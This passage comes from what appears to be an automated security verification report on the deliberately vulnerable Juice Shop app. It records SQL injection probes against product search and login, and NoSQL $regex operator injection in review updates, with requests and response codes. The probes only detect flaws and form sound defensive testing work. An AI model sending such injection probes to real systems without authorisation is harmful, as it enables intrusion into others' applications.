content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 11** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 13** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  crafted 500 · 200

the agent said: "q is concatenated unsanitized into LIKE clause, so a single quote breaks out and alters query logic"
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-005-879ca3f950973632-exchanges.json`, `evidence/T-005-879ca3f950973632-poc.har`, `evidence/T-005-879ca3f950973632-sql-injection-in-product-search-query-http-1.png`, `evidence/T-005-879ca3f950973632-sql-injection-in-product-search-query-http-2.png` · [test details](#details-t-005)

<a id="t-035"></a>
#### 🟥 T-035 · SQL injection in product search query — routes/search.ts:23

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-035)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-19 19:41 UTC | [F-035](../assessment/appsec-assessment-juice-shop-standard.html#t-035) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 6, 12: no engine error; balanced '"', steps 8, 14: no engine error; balanced '`', steps 10, 16: no engine error; syntax break "'", steps 5, 11: engine error; syntax break '"', steps 7, 13: no engine error; syntax break '`', steps 9, 15: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **6** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **10** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **12** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-035-d56f76f394c51b7d-sql-injection-in-product-search-query-http-1.png](evidence/T-035-d56f76f394c51b7d-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-035-d56f76f394c51b7d-sql-injection-in-product-search-query-http-2.png](evidence/T-035-d56f76f394c51b7d-sql-injection-in-product-search-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-035-d56f76f394c51b7d-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 11, whose answer is withheld or not kept; the excerpt of step 12, whose answer is withheld or not kept. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 7, 8, 9, 10, 13, 14, 15, 16.

```text
Test agent's account: Sending a single quote in the search q parameter breaks the SQL query (500 engine error), while an escaped/balanced quote pair does not, demonstrating that q is concatenated unsanitized into the raw SQL statement and is injectable.
```

**Attack · step 5** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Single unescaped quote in q causes a 500 engine error (SQL syntax break)
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Balanced double-quote pair in q returns normally
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 11** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Repeat of the breaking quote input confirms the error is stable
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 12** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Repeat of the balanced control confirms it stays clean
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 8** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 10** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 14** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 16** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 7** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 9** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 13** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 15** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  crafted 500 · 200

the agent said: "q is concatenated unsanitized into a LIKE clause; probe for SQL control-character errors."
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-035-d56f76f394c51b7d-exchanges.json`, `evidence/T-035-d56f76f394c51b7d-poc.har`, `evidence/T-035-d56f76f394c51b7d-sql-injection-in-product-search-query-http-1.png`, `evidence/T-035-d56f76f394c51b7d-sql-injection-in-product-search-query-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-035](../assessment/appsec-assessment-juice-shop-standard.html#t-035) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/search.ts|CWE-89`

<a id="t-011"></a>
#### 🟥 T-011 · SQL injection in login query enables authentication bypass — routes/login.ts:34

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-19 19:42 UTC | [F-011](../assessment/appsec-assessment-juice-shop-standard.html#t-011) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 6, 12: no engine error; balanced '"', steps 8, 14: no engine error; balanced '`', steps 10, 16: no engine error; syntax break "'", steps 5, 11: engine error; syntax break '"', steps 7, 13: no engine error; syntax break '`', steps 9, 15: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **9** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **14** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **15** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **16** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Evidence images

![Evidence image evidence/T-011-e1a7ebb6d9038ed5-sql-injection-in-login-query-enables-authentication-bypass-http-1.png](evidence/T-011-e1a7ebb6d9038ed5-sql-injection-in-login-query-enables-authentication-bypass-http-1.png)

![Evidence image evidence/T-011-e1a7ebb6d9038ed5-sql-injection-in-login-query-enables-authentication-bypass-http-2.png](evidence/T-011-e1a7ebb6d9038ed5-sql-injection-in-login-query-enables-authentication-bypass-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-011-e1a7ebb6d9038ed5-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 11, whose answer is withheld or not kept; the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 12, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 8, 10, 13, 14, 15, 16.

```text
Test agent's account: Sending an unbalanced single quote in the login email field causes a backend SQL engine error (HTTP 500), while a balanced pair of quotes or other characters returns the normal 401 unauthorized response, demonstrating the email value is concatenated directly into the SQL query without sanitization or parameter binding.
```

**Attack · step 5** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Single quote in email breaks SQL syntax
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"email":"nonexistent_vrff122df54@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 11** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Repeat single-quote break (control #2)
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"email":"nonexistent_vrff122df54@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced double single-quote does not break syntax
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"email":"nonexistent_vrff122df54@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 12** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat balanced control #2
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"email":"nonexistent_vrff122df54@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Double-quote character has no effect on SQL (non-breaking)
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"email":"nonexistent_vrff122df54@example.com\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 9** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Backtick character has no effect on SQL (non-breaking)
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"email":"nonexistent_vrff122df54@example.com`"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 8** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"email":"⟦nonexistent_vrff122df54@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 10** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"email":"⟦nonexistent_vrff122df54@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 14** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"email":"⟦nonexistent_vrff122df54@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 16** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"email":"⟦nonexistent_vrff122df54@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 13** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"email":"⟦nonexistent_vrff122df54@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 15** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"email":"⟦nonexistent_vrff122df54@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login
Responses  crafted 500 · 401

the agent said: "Testing control-character handling on email field to check for SQL syntax break before injection attempt (vrff122df54)."
```

</details>

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-011-e1a7ebb6d9038ed5-exchanges.json`, `evidence/T-011-e1a7ebb6d9038ed5-poc.har`, `evidence/T-011-e1a7ebb6d9038ed5-sql-injection-in-login-query-enables-authentication-bypas…`, `evidence/T-011-e1a7ebb6d9038ed5-sql-injection-in-login-query-enables-authentication-bypas…` · [test details](#details-t-011)

<a id="t-012"></a>
#### 🟨 T-012 · SQL injection in login query — routes/login.ts:34

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🔴 Critical, unchanged | CWE-89 · injection | clear | 2026-12-19 19:43 UTC | [F-012](../assessment/appsec-assessment-juice-shop-standard.html#t-012) |

**Why not confirmed:** No proof: the test ran, but the controls stopped at step 6, where control 'break ' #1' got no answer.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — No HTTP response was recorded for this test.
- **Result** — the controls stopped at step 6, where control 'break ' #1' got no answer.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the controls stopped at step 6, where control 'break ' #1' got no answer.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login

the agent said: "A SQL quote in email breaks the backend query, confirming injection before auth-bypass template."

experiment check: the controls stopped at step 6, where control 'break ' #1' got no answer
```

</details>

Cross-run key `routes/login.ts|CWE-89` · [test details](#details-t-012)

### NoSQL injection

<a id="t-119"></a>
#### 🟥 T-119 · NoSQL operator injection in review update — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟡 Medium → 🟠 High** | CWE-943 · injection | not-reviewed | 2026-12-19 19:56 UTC | [F-119](../assessment/appsec-assessment-juice-shop-standard.html#t-119) |

**What the test showed:** NoSQL injection through id, because only a syntax break in id makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced '$regex', steps 7, 9: no engine error; syntax break '$regex', steps 6, 8: engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity Medium → High.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **6** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **7** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **8** | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| **9** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |

##### Evidence images

![Evidence image evidence/T-119-2592a40a9c8d0a7f-nosql-operator-injection-in-review-update-http-1.png](evidence/T-119-2592a40a9c8d0a7f-nosql-operator-injection-in-review-update-http-1.png)

![Evidence image evidence/T-119-2592a40a9c8d0a7f-nosql-operator-injection-in-review-update-http-2.png](evidence/T-119-2592a40a9c8d0a7f-nosql-operator-injection-in-review-update-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-119-2592a40a9c8d0a7f-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 6, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; the excerpt of step 8, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept.

```text
Test agent's account: An authenticated user sent an object (MongoDB operator syntax) as the id field to PATCH /rest/products/reviews. Injecting a syntactically broken $regex operator caused a backend engine error (500), while the balanced counterpart with the same operator succeeded (200), proving the id value is parsed as a live MongoDB query operator rather than treated as a literal document id string.
```

**Attack · step 6** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: Sent id as a broken $regex operator object
Verifier's observation: engine error
⟦"id":{"$regex":"(vrfab35724a6fae8063"}⟧: unbalanced regex operator sent as id, breaking the query engine
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfab35724a-test",⟦"id":{"$regex":"(vrfab35724a6fae8063"}⟧}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Same $regex operator, syntactically balanced, succeeds
Verifier's observation: no engine error
⟦"id":{"$regex":"vrfab35724a6fae8063"}⟧: balanced regex operator, same field, succeeds normally
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfab35724a-test",⟦"id":{"$regex":"vrfab35724a6fae8063"}⟧}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 8** · `PATCH /rest/products/reviews` as account-1 → 500, 2673 bytes

```text
Test agent: Repeat of broken operator, confirms reproducible engine error
Verifier's observation: engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfab35724a-test","id":{"$regex":"(vrfab35724a6fae8063"}}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 9** · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Test agent: Repeat of balanced operator, confirms reproducible success
Verifier's observation: no engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrfab35724a-test","id":{"$regex":"vrfab35724a6fae8063"}}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 5 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  crafted 500 · 200

the agent said: "req.body.id accepts a NoSQL operator object"
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-119-2592a40a9c8d0a7f-exchanges.json`, `evidence/T-119-2592a40a9c8d0a7f-poc.har`, `evidence/T-119-2592a40a9c8d0a7f-nosql-operator-injection-in-review-update-http-1.png`, `evidence/T-119-2592a40a9c8d0a7f-nosql-operator-injection-in-review-update-http-2.png` · [test details](#details-t-119)

<a id="t-158"></a>
#### 🟥 T-158 · Review update without ownership check — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-943 · injection | not-reviewed | 2026-12-19 19:58 UTC | [F-158](../assessment/appsec-assessment-juice-shop-standard.html#t-158) |

**What the test showed:** NoSQL injection through id, because only a syntax break in id makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced '$regex', steps 13, 15: no engine error; syntax break '$regex', steps 12, 14: engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 7 | `GET /rest/products/1/reviews` | account-2 | 200, 369 bytes |
| **12** | `PATCH /rest/products/reviews` | account-2 | 500, 2673 bytes |
| **13** | `PATCH /rest/products/reviews` | account-2 | 200, 41 bytes |
| **14** | `PATCH /rest/products/reviews` | account-2 | 500, 2673 bytes |
| **15** | `PATCH /rest/products/reviews` | account-2 | 200, 41 bytes |

##### Evidence images

![Evidence image evidence/T-158-277873f9be3a4cb3-review-update-without-ownership-check-http-1.png](evidence/T-158-277873f9be3a4cb3-review-update-without-ownership-check-http-1.png)

![Evidence image evidence/T-158-277873f9be3a4cb3-review-update-without-ownership-check-http-3.png](evidence/T-158-277873f9be3a4cb3-review-update-without-ownership-check-http-3.png)

![Evidence image evidence/T-158-277873f9be3a4cb3-review-update-without-ownership-check-explanation-1.png](evidence/T-158-277873f9be3a4cb3-review-update-without-ownership-check-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-158-277873f9be3a4cb3-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 12, whose answer is withheld or not kept; the excerpt of step 13, whose answer is withheld or not kept; the excerpt of step 14, whose answer is withheld or not kept; the excerpt of step 15, whose answer is withheld or not kept.

```text
Test agent's account: id sent as a $regex object to PATCH reviews. Broken regex caused 500; balanced version returned 200, showing id is parsed as a query operator, not a literal. The claim this lets overwriting another account's review comes from source code, not from these steps; no response body was seen showing an actual overwrite.
```

**Attack · step 12** · `PATCH /rest/products/reviews` as account-2 → 500, 2673 bytes

```text
Test agent: Broken $regex sent as id
Verifier's observation: engine error
⟦"id":{"$regex":"(vrff9887a522113d5b3"}⟧: Unbalanced operator object sent as id
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrff9887a52 overwritten message",⟦"id":{"$regex":"(vrff9887a522113d5b3"}⟧}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 13** · `PATCH /rest/products/reviews` as account-2 → 200, 41 bytes

```text
Test agent: Balanced $regex sent as id
Verifier's observation: no engine error
⟦"id":{"$regex":"vrff9887a522113d5b3"}⟧: Balanced operator object, used as control
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrff9887a52 overwritten message",⟦"id":{"$regex":"vrff9887a522113d5b3"}⟧}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 14** · `PATCH /rest/products/reviews` as account-2 → 500, 2673 bytes

```text
Test agent: Repeat of broken $regex
Verifier's observation: engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrff9887a52 overwritten message","id":{"$regex":"(vrff9887a522113d5b3"}}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 15** · `PATCH /rest/products/reviews` as account-2 → 200, 41 bytes

```text
Test agent: Repeat of balanced $regex
Verifier's observation: no engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

{"message":"vrff9887a52 overwritten message","id":{"$regex":"vrff9887a522113d5b3"}}

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 5 HTTP responses, including responses to syntax-breaking and balanced inputs. Request entries without a recorded response: 1.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  crafted 500 · 200

the agent said: "Control-character probe on id input to establish baseline engine error behavior before operator challenge"
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-158-277873f9be3a4cb3-exchanges.json`, `evidence/T-158-277873f9be3a4cb3-poc.har`, `evidence/T-158-277873f9be3a4cb3-review-update-without-ownership-check-http-1.png`, `evidence/T-158-277873f9be3a4cb3-review-update-without-ownership-check-http-3.png`, `evidence/T-158-277873f9be3a4cb3-review-update-without-ownership-check-explanation-1.png` · [test details](#details-t-158)

<a id="t-040"></a>
#### 🟨 T-040 · NoSQL $where injection in product reviews and order tracking

**Undecided** · confidence low · 🟠 High, unchanged

**Limits:** 2 of 2 variants tested. The evidence does not establish a conclusive result for this finding.

[test details](#details-t-040)

##### ⬜ Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
